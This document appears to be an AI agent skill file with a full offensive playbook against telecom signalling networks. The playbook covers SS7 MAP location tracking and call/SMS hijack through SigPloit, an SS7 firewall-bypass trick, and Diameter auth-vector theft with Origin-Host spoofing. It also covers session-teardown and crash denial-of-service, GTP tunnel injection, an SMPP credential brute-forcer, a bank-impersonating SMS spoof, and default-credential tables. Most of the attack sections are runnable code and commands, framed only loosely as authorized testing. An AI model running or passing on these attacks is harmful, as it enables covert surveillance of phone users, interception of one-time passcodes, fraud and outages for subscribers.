---
name: hunt-ss7
description: >
  SS7 / Diameter telecom attack skill for authorized security assessments and research.
  Covers both internet-accessible telecom targets (Diameter DEAs, GTP-C nodes, SMPP servers,
  SS7-over-SIP gateways, OAM web interfaces) and telecom-network-internal targets (MAP/HLR/VLR
  via IPX/GRX). Attack techniques: Diameter S6a AIR/CLR/ISD/STR, Origin-Host impersonation,
  session-ID oracle, GTP tunnel hijacking, SMPP bind+spoof, MAP SRI-SM/PSI/UpdateLocation,
  TCAP extended-tag bypass, SigPloit, ss7_exploit.py. Use whenever the target is a telecom
  operator, SS7/SIGTRAN node, Diameter DEA/HSS/PCRF, GTP-C node, SMSC, or any
  SS7-adjacent system. Also triggers for: "MAP attack", "SRI-SM", "IMSI", "HLR", "VLR",
  "STP", "SIGTRAN", "M3UA", "SCTP telecom", "Diameter", "S6a", "GTP", "SMPP", "SMS spoof",
  "SS7 firewall bypass", "subscriber location", "intercept SMS", "telecom pentest".
---

## Network Boundary — What's Internet-Accessible vs What Needs IPX

**Critical distinction.** MAP attacks (SRI-SM, PSI, UpdateLocation) target HLRs/VLRs that
sit inside operator networks. They are NOT reachable from the public internet — a point code
(SS7 network address) requires a carrier contract or IPX/GRX provider relationship.

What IS directly reachable from a datacenter VPS:

| Target | Port | Protocol | Attack surface |
|--------|------|----------|----------------|
| Diameter DEA | 3868 TCP/SCTP | Diameter RFC 6733 | S6a AIR, Origin-Host impersonation, session teardown, DoS |
| Diameter Gx PCRF | 3868 TCP | Diameter Gx | Policy rule injection, subscriber throttle bypass |
| Diameter Ro (online charging) | 3868 TCP | Diameter Ro | Credit manipulation, free data |
| Diameter Sh (IMS profile) | 3868 TCP | Diameter Sh | Subscriber profile read/write |
| GTP-C (EPC S11/S5/S8) | 2123 UDP | GTPv2 | Tunnel creation, session hijacking, DoS |
| GTP-U (data plane) | 2152 UDP | GTPv1 | Packet injection into subscriber tunnels |
| SMPP | 2775 TCP | SMPP v3.4/5.0 | SMS spoof/intercept (if creds obtained) |
| SS7-over-SIP gateway | 5060/5061 TCP | SIP + ISUP | ISUP manipulation, number spoofing |
| OAM/EMS web interfaces | 80/443/8080/8443 | HTTP | Admin access, config export, subscriber data |
| Legacy OSS | 23/22 | Telnet/SSH | Direct CLI on telecom equipment |
| SNMP on RAN/core | 161/162 UDP | SNMPv1/v2c | Community string brute, MIB dump |

For MAP attacks: either get a test interconnect from the operator (standard for authorized
pentests) or use the IPX/GRX route described at the bottom of this skill.

---

## Protocol Stack (bottom to top)

```
Transport:    SCTP (ports 2904/2905/3868/14001) or M3UA-over-TCP
Adaptation:   M3UA (RFC 4666) — ASPUP → ASPAC → ASPACT handshake
Network:      SCCP (GT addressing, SSN routing)
Session:      TCAP (Begin/Continue/End dialogs)
Application:  MAP (2G/3G) or Diameter S6a/S6d (4G/5G)
```

---

## Vantage Gate — Do This First

**SCTP from residential/Docker fails.** A datacenter VPS is mandatory to separate "target has no listener" from "our SCTP packets are dropped before they arrive."

```bash
# Verify SCTP egress from your vantage (must succeed before any target work)
modprobe sctp
sctp_darn -H 0.0.0.0 -P 11112 -h 127.0.0.1 -p 11111 -l &
sctp_darn -H 0.0.0.0 -P 11111 -h 127.0.0.1 -p 11112 -s
# If loopback works but remote targets all return ICMP type 3 code 2 (proto 132 unreachable):
# → targets have no SCTP listeners, not a vantage issue

# Colima VM (kernel 6.8+) works; Docker Desktop linuxkit does not
# macOS host: kernel lacks SCTP — only Scapy raw craft works, unreliable
```

Checklist before claiming any SCTP result:
- [ ] `sctp_darn` loopback test passes on this vantage
- [ ] `lsmod | grep sctp` shows the module loaded
- [ ] At least one SCTP probe captured with tcpdump showing INIT sent

---

## Target Discovery

### Shodan / Censys (TCP-only — Shodan has zero SCTP records)
```bash
# Shodan dorks for SIGTRAN/Diameter nodes
shodan search 'port:3868 product:diameter'
shodan search 'port:2905'
shodan search 'port:2904 org:telecom'
# Censys
censys search 'services.port=3868 and services.transport_protocol=TCP'
```

### BGP / ASN enumeration
```bash
# Find operator ASNs, then enumerate their IP space
whois -h whois.radb.net -- '-i origin AS<number>'
# MCC/MNC to operator: https://www.mcc-mnc.com/
```

### Banner classification (TCP targets on SIGTRAN ports)
Once a TCP host accepts on 3868/2905:
- Sends valid M3UA ASPUP (`lab/attack/m3ua.py`) → check for ASPUP-ACK (class 3, type 4)
- Sends Diameter CER (`ss7_exploit.py --mode cer`) → check for CEA (command 257, R-bit clear)
- Zero bytes back to both → non-M3UA service squatting on the port (not exploitable via this path)
- Length-echoing reply with `0xa1` version byte → tarpit/middlebox (drop it)

---

## M3UA Association (SCTP path)

```bash
# Full campaign from VPS — runs ASPUP against all targets in file
cd <ss7-lab>/lab/attack
bash run_campaign.sh  # reads SCTP-TARGETS.txt, logs to assoc_raw.txt

# Manual single target
python3 m3ua.py --host <STP-IP> --port 2905
# Success: receives ASPUP-ACK (class 3, type 4), then sends ASPAC
# Failure: SCTP_CANT_STR_ASSOC / errno 92 → no SCTP listener
```

M3UA handshake sequence:
1. SCTP INIT → INIT-ACK → COOKIE-ECHO → COOKIE-ACK
2. ASPUP (class 3, type 1, with ASP Identifier param 0x0011)
3. ASPUP-ACK (class 3, type 4) — if received, association is live
4. ASPAC (class 4, type 1, with TMT 0x000B + RC 0x0006)
5. ASPAC-ACK (class 4, type 4) — now carrying traffic

After association: SCCP/TCAP/MAP frames go in M3UA DATA messages (class 1, type 1).

---

## MAP Attacks (2G/3G)

### SRI-SM (Send Routing Info for Short Message) — the classic location leak

Queries the HLR to find which VLR currently serves the target MSISDN.
Returns: IMSI + current MSC/SGSN address.

```python
# Via SigPloit
from SigPloit.ss7.map.map_send_routing_info_for_sm import MapSendRoutingInfoForSM
attack = MapSendRoutingInfoForSM(
    msisdn="+13102601234",
    sccp_gt_src="<our-GT>",
    sccp_gt_dst="<HLR-GT>"
)
attack.run()
```

What a successful SRI-SM gives you:
- **IMSI** → used in all subsequent MAP operations and Diameter queries
- **MSC address** → the VLR currently serving the subscriber (their cell location)
- **VLR address** → needed for PSI

### PSI (ProvideSubscriberInfo) — precise location from VLR

Send to the VLR address returned by SRI-SM. Returns cell ID + LAC → maps to GPS coordinates.

```python
from SigPloit.ss7.map.map_psi import MapPSI
psi = MapPSI(imsi="<IMSI-from-SRI-SM>", vlr_gt="<VLR-GT>", ...)
psi.run()
```

### TCAP Extended-Tag PSI Bypass (active-in-wild since Q4 2024)

Standard PSI is blocked by most modern SS7 firewalls by IMSI filtering on the TCAP operation tag.
The bypass inserts a non-standard TCAP tag `9f 00` before the ProvideSubscriberInfo operation
tag. The firewall misses IMSI filtering; the target HLR/VLR parses it correctly.

```python
# In ss7_exploit.py, --mode tcap-psi
python3 <ss7-lab>/ss7_exploit.py --mode tcap-psi --msisdn 13102601234
# TCAP frame structure: 30 13 9f 00 08 ... (non-standard tag prefix)
```

Also reportedly sold commercially (~$5k) as of Q4 2024. Variants may differ in tag encoding;
try `9f 00`, `9f 01`, `bf 00` prefixes if one is blocked.

### UpdateLocation — subscriber hijack

Register the target subscriber at an attacker-controlled fake VLR.
Effect: inbound calls and SMS are routed to your fake MSC → intercept.

**High-impact, high-noise.** The subscriber's actual phone stops receiving calls/SMS
during the attack window. Use only when explicitly in scope.

```python
from SigPloit.ss7.map.map_update_location import MapUpdateLocation
ul = MapUpdateLocation(
    imsi="<IMSI>",
    hlr_gt="<HLR-GT>",
    fake_vlr_gt="<attacker-GT>",
    fake_msc_gt="<attacker-GT>"
)
ul.run()
# Restore: send another UpdateLocation to re-register at the real VLR
```

### AnyTimeInterrogation

Pull IMEI, cell ID, IMSI, subscriber state in one request. Many operators have this
inadequately restricted. Requires SCCP GT with appropriate permissions.

---

## Diameter S6a Attacks (4G/5G)

All modes in `ss7_exploit.py`. Target port: 3868 (TCP or SCTP).

### CER probe / fingerprint
```bash
python3 ss7_exploit.py --host <DEA-IP> --mode cer
# Returns: peer capabilities, Origin-Host/Realm, supported apps
# Look for app-id 16777251 (S6a) in CEA — confirms HSS-facing node
```

### S6a AIR — Authentication-Information-Request

Proves HLR/HSS reach. If accepted: returns auth vectors (RAND, AUTN, XRES) for the IMSI.
Auth vectors can be used to impersonate the subscriber at a rogue eNB.

```bash
python3 ss7_exploit.py \
  --host <HSS-or-DEA-IP> \
  --dest-realm epc.mnc001.mcc310.3gppnetwork.org \
  --imsi 310260123456789 \
  --mode air
```

**Origin-Host Impersonation**: many DEAs validate Origin-Host by realm suffix only (not TLS CN).
Claim a known MME hostname in the Origin-Host AVP to bypass auth checks:
```bash
python3 ss7_exploit.py --host <DEA-IP> --dest-realm <realm> \
  --origin-host mme1.epc.mnc001.mcc310.3gppnetwork.org --mode air
```
Find valid MME hostnames via previous CER probes or OSINT (operator network docs, Shodan banners).

### Session-ID Oracle → Session Teardown DoS

freeDiameter/OpenDiameter session IDs are predictable:
`<hostname>;<boot_epoch>;<monotonic_counter>;<extra>`

Enumerate monotonic counter to guess live session IDs, then STR (Session-Termination-Request)
to silently tear down active subscriber sessions.

```bash
python3 ss7_exploit.py \
  --host <DEA-IP> --dest-realm <realm> \
  --target-host diameter.epc.mnc001.mcc310.3gppnetwork.org \
  --mode oracle
```

**Impact**: subscriber sessions drop silently; looks like network fault. Use only when DoS
is in scope.

### Grouped-AVP Depth Bomb (crash/DoS)

RFC 6733 §4.4 has no recursion limit. Stacks that recurse naively (libDiameter, some OpenIMS
forks) crash at ~30 nesting levels.

```bash
python3 ss7_exploit.py --host <target> --mode depthbomb
```

---

---

## GTP-C Attacks (internet-accessible, 4G EPC)

GTP-C (port 2123 UDP) manages bearer sessions on S11 (MME↔SGW), S5/S8 (SGW↔PGW), and
sometimes S2b (ePDG). Misconfigured PGWs/SGWs accept Create Session Requests from
unauthenticated sources.

### Discovery
```bash
# Shodan for exposed GTP
shodan search 'port:2123'
shodan search 'port:2152 product:GTP'

# nmap UDP scan (slow; GTP has no banner)
nmap -sU -p 2123,2152 --open <IP-range>
```

### GTP-C fingerprint / echo
```bash
# gr-gsm or custom; gtpv2-proxy; or:
python3 - <<'EOF'
import socket, struct
# GTPv2 Echo Request: version=2, spare=0, T=0, S=0, seq=1
pkt = struct.pack(">BBHI", 0x40, 1, 8, 1)  # flags, msg_type, length, seq+spare
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.settimeout(3)
s.sendto(pkt, ("<TARGET>", 2123))
print(s.recv(256).hex())
EOF
```

### Create Session Request — spoof a subscriber
If the SGW/PGW does not validate the source IP against a whitelist, you can create a bearer
for an arbitrary IMSI/MSISDN, routing the subscriber's data plane through your IP.

Tools: `gtp-scan`, `gr-scan`, or craft via Scapy's `GTPv2` layer.

```python
from scapy.contrib.gtp import GTPv2_Header, IE_IMSI, IE_MobileEquipmentIdentity, \
    IE_ServingNetwork, IE_RATType, IE_FullyQualifiedTEID, IE_APN, \
    IE_SelectionMode, IE_PDNType, IE_PAA, IE_MaximumAPN_Restriction, \
    IE_AggregateMaximumBitRate, IE_BearerContext, IE_EPSBearerID, IE_EPS_BearerQoS
from scapy.all import *

# Build a minimal Create Session Request
# Full implementation: use gtp-scan or gtpv2-proxy project
```

### GTP-U packet injection
If you have a TEID (tunnel endpoint ID, obtained from a successful CSReq), inject arbitrary
IP packets into the subscriber's data tunnel:

```python
# GTP-U injection: outer UDP to 2152, GTPv1 header with known TEID, inner IP packet
pkt = (IP(dst="<SGW>")/UDP(dport=2152)/
       GTP_U_Header(teid=<TEID>)/
       IP(src="<victim-subscriber-IP>", dst="8.8.8.8")/
       TCP(dport=80)/"GET / HTTP/1.1\r\nHost: 8.8.8.8\r\n\r\n")
send(pkt)
```

**Impact of successful GTP attacks**: subscriber data interception, free data (bypassing
charging), subscriber identity spoofing, service disruption.

### GTP firewall indicators
- Echo Request → no reply: firewall drops unknown sources
- Echo Request → Echo Response: node is live; try CSReq
- CSReq → CSResp with cause "No resources available" (73): node validates but rejects
- CSReq → no reply: IP-whitelist based filtering

---

## SMPP Attacks (internet-accessible)

SMPP (Simple Message Peer-to-Peer Protocol, port 2775 TCP) connects SMSCs to external
short message entities (ESMEs). Exposed SMSCs with weak credentials allow SMS spoofing.

### Discovery
```bash
shodan search 'port:2775'
nmap -p 2775 --open -sV <IP-range>
```

### SMPP bind brute-force
Credentials are `system_id` + `password` (max 16 chars each). Common defaults:

| system_id | password |
|-----------|----------|
| smpp | smpp |
| test | test |
| admin | admin |
| smppclient | smppclient |

```bash
# smppbf (SMPP brute forcer) or custom
python3 -c "
import socket, struct

def smpp_bind(host, port, sid, pw):
    # SMPP bind_transmitter PDU
    sid_b = sid.encode() + b'\x00'
    pw_b  = pw.encode()  + b'\x00'
    body  = sid_b + pw_b + b'SMPP\x00' + b'\x34' + b'\x00' + b'\x01'
    hdr   = struct.pack('>IIII', 16+len(body), 0x00000002, 0, 1)
    s = socket.socket()
    s.settimeout(5)
    s.connect((host, port))
    s.send(hdr + body)
    resp = s.recv(256)
    return struct.unpack('>I', resp[8:12])[0] == 0  # status 0 = OK
"
```

### SMS spoof (after successful bind)
```python
# submit_sm PDU: src_addr spoofed to any alphanumeric or E.164
# smpplib makes this easy
import smpplib.client, smpplib.consts

client = smpplib.client.Client('<SMSC-IP>', 2775)
client.connect()
client.bind_transceiver(system_id='<cred>', password='<cred>')
client.send_message(
    source_addr_ton=smpplib.consts.SMPP_TON_ALNUM,
    source_addr_npi=smpplib.consts.SMPP_NPI_UNKNOWN,
    source_addr='YourBank',
    dest_addr_ton=smpplib.consts.SMPP_TON_INTL,
    destination_addr='<victim-MSISDN>',
    short_message=b'Your OTP is 123456',
)
```

**Impact**: OTP bypass (if OTPs route through this SMSC), phishing via trusted sender IDs,
SMS intercept if the SMSC routes inbound messages to bound ESME.

---

## Diameter Extended Attack Surface

Beyond S6a (already covered), internet-exposed DEAs often multiplex other interfaces:

### Diameter Gx — Policy (PCRF)
Controls per-subscriber QoS rules. If the PCRF accepts unauthenticated RAR (Re-Auth-Request)
or CCR (Credit-Control-Request):

```bash
# CCR-I with zero Requested-Service-Unit → may return CCA with granted quota info
python3 ss7_exploit.py --host <PCRF-IP> --mode ccr --app-id 16777238  # Gx app-id
```

Successful: returns CCA with subscriber's current policy rules (rate limits, APN, QCI).
Modify and re-inject via RAR to throttle or upgrade subscriber bandwidth.

### Diameter Ro — Online Charging (OCS)
App-id 4. CCR-I with IMSI and service-info to query remaining credit:

```bash
python3 ss7_exploit.py --host <OCS-IP> --mode ccr --app-id 4 --imsi <IMSI>
```

Successful: CCA with Granted-Service-Unit → remaining data/voice credit visible.
Recharge attack: send CCR-U with negative Used-Service-Unit to roll back consumption.

### Diameter Sh — IMS Subscriber Profile (HSS)
App-id 16777217. UDR (User-Data-Request) pulls the subscriber's IMS profile (phone book,
VoIP routing, service triggers):

```bash
python3 ss7_exploit.py --host <HSS-IP> --mode udr --app-id 16777217 \
    --imsi <IMSI> --data-ref 0  # data-ref 0 = RepositoryData
```

PNR (Push-Notification-Request): server-push to trigger re-registration, useful for
forcing a subscriber to re-authenticate and capturing the new auth flow.

### Diameter S6d — SGSN (2G/3G equivalent of S6a)
App-id 16777268. Same AIR/ULR attacks as S6a but against legacy SGSN-facing HSS interface.
Some HSS implementations expose both S6a and S6d on the same DEA.

### Cancel-Location-Request (CLR) — force subscriber re-registration
Sent by HSS to MME/SGSN to deregister a subscriber. If the DEA accepts CLR from an
unauthenticated source, you can force any subscriber to drop and re-register (brief service
interruption, then captures new auth flow):

```python
# CLR: command 317, app 16777251 (S6a)
# AVPs: Session-Id, Auth-Session-State, Origin-Host, Origin-Realm,
#        Destination-Host, User-Name (IMSI), Cancellation-Type (0=mme-update-procedure)
python3 ss7_exploit.py --host <DEA> --dest-realm <realm> --mode clr --imsi <IMSI>
```

### Insert-Subscriber-Data (ISD) — modify subscriber profile
Sent by HSS to MME to update subscription data. Injecting a forged ISD can alter APN,
charging characteristics, or service restrictions for the subscriber.

---

## OAM / Web Interface Attacks

Telecom equipment (MSCs, HLRs, SMSCs, PCRFs, EMS platforms) often exposes:

### Discovery
```bash
# Common OAM ports
nmap -p 80,443,8080,8443,8008,9090,4848,7001,7002,9443 --open -sV <telecom-IP-range>

# Common paths on EMS/OSS platforms
/ems/           # Ericsson ENM/OSS-RC
/omc/           # Nokia NetAct
/hpov/          # HP OpenView
/NMS/           # generic NMS
/ssomanager/    # Huawei iManager
/api/v1/        # REST APIs on modern network functions
```

### Default credentials on common platforms

| Platform | Default user | Default password |
|----------|-------------|-----------------|
| Ericsson ENM | administrator | TestPassw0rd or Administrator1! |
| Nokia NetAct | netact | netact |
| Huawei iManager | admin | Admin@123 |
| Ulticom SMF | admin | admin |
| Mavenir SMSC web | admin | Mavenir1! |
| OpenHSS | hss | hss123 |

### REST APIs on virtualized / cloud-native NFs
5G core NFs (AMF, SMF, UPF, AUSF, UDM) expose 3GPP SBI (Service Based Interface) as
HTTPS REST APIs. Misconfigured deployments omit mutual TLS:

```bash
# Probe 3GPP SBI endpoints
curl -sk https://<NF-IP>/nudm-sdm/v2/imsi-<IMSI>/nssai
curl -sk https://<NF-IP>/nausf-auth/v1/ue-authentications -d '{"supiOrSuci":"imsi-<IMSI>"}'
curl -sk https://<NF-IP>/namf-comm/v1/ue-contexts/imsi-<IMSI>
# Successful: returns subscriber data/auth challenges without OAuth2 token
```

---

## Lab Environment

```bash
# Docker lab (SigPloit + tools)
cd <ss7-lab>/lab
docker build -t ss7lab .
docker run --rm -it --privileged ss7lab bash

# Attack scripts
<ss7-lab>/lab/attack/m3ua.py        # M3UA client
<ss7-lab>/lab/attack/dia_probe.py   # Diameter prober
<ss7-lab>/lab/attack/run_campaign.sh # bulk SCTP campaign
<ss7-lab>/ss7_exploit.py            # full toolkit

# SCTP kernel module (Linux only)
modprobe sctp
pip install pysctp   # Python SCTP bindings
```

---

## Attack Chain Summary

```
OSINT → target IPs (Shodan: 3868/2123/2775/2904/2905)
  ↓
Choose path based on exposed service:

── INTERNET-ACCESSIBLE ───────────────────────────────────────────────────────
│
├─ port 3868 (Diameter DEA)
│   CER probe → fingerprint realm + apps
│   ├─ S6a (16777251): AIR w/ origin-host spoof → auth vectors
│   │   CLR → force re-registration | ISD → modify subscriber profile
│   ├─ Gx (16777238): CCR → policy read/modify
│   ├─ Ro (4):        CCR → credit oracle/recharge
│   └─ Sh (16777217): UDR → IMS profile read
│
├─ port 2123 UDP (GTP-C)
│   Echo → fingerprint → Create Session Req (spoof IMSI)
│   → TEID returned → GTP-U packet injection into tunnel
│
├─ port 2775 TCP (SMPP)
│   bind_transceiver brute-force → SMS spoof/intercept
│
├─ port 80/443/8080 (OAM/EMS)
│   default creds → subscriber data, config export, CLI
│   5G SBI REST: /nudm-sdm /nausf-auth /namf-comm (no mTLS → data leak)
│
── TELECOM NETWORK REQUIRED (IPX/GRX or test interconnect) ──────────────────
│
└─ M3UA via SCTP (from datacenter VPS + operator point code)
    ASPUP → ASPAC → SCCP/MAP
    ├─ SRI-SM → IMSI + VLR address
    ├─ PSI → cell ID + LAC (+ TCAP extended-tag bypass if firewall)
    └─ UpdateLocation → subscriber hijack
```

---

## Evidence Requirements

For any finding to be reportable:
- **SRI-SM**: show the raw TCAP response with IMSI and MSC-Number fields decoded
- **PSI**: show cell ID + LAC + decoded GPS coordinates from public CGI databases
- **UpdateLocation**: capture the UpdateLocationAck + confirm inbound SMS routes to attacker MSC
- **Diameter AIR**: show the Authentication-Info AVP in the response (RAND/AUTN present)
- **Origin-Host impersonation**: show that the query was accepted using the spoofed identity (CEA R-bit clear, AIR response)
- **Session teardown**: show the STR sent and confirm subscriber session dropped (follow-up probe shows session gone)

All raw frames should be captured with Wireshark/tcpdump and attached as pcap.

---

## SS7 Firewall Indicators

| Behavior | Likely cause |
|----------|-------------|
| SRI-SM accepted, PSI rejected | Firewall blocks PSI to external GTs |
| PSI with standard tag dropped, extended-tag passes | TCAP operation-tag filter active |
| UpdateLocation rejected with MAP error 34 (systemFailure) | VLR rejects external UpdateLocation |
| Diameter AIR returns DIAMETER_ERROR_UNKNOWN_SERVING_NODE | Realm-based routing, Origin-Host not trusted |
| TCP connect OK, zero bytes to ASPUP | Not M3UA; skip |
| Length-echo reply, `0xa1` version byte | Tarpit/middlebox; skip |

---

## IPX/GRX Entry Path (realistic authorized engagement)

Residential/datacenter internet access reaches only exposed DEAs. The classic MAP path
requires being on the IPX (International Packet Exchange) or GRX (GPRS Roaming Exchange):

1. Roaming-capable SIM → triggers GRX registration for data roaming
2. Run `osmo-stp` / `libosmo-sccp` as a fake VLR on a machine behind an IPX provider
   (Comfone, BICS, Telenor Connexion)
3. Point-code assigned by the provider + monthly cost
4. Unlocks genuine MAP access against any roaming subscriber

This requires a commercial contract. For authorized penetration tests against operators,
request a test interconnect directly from the operator (they can assign you a test point-code
and open a firewall exception).
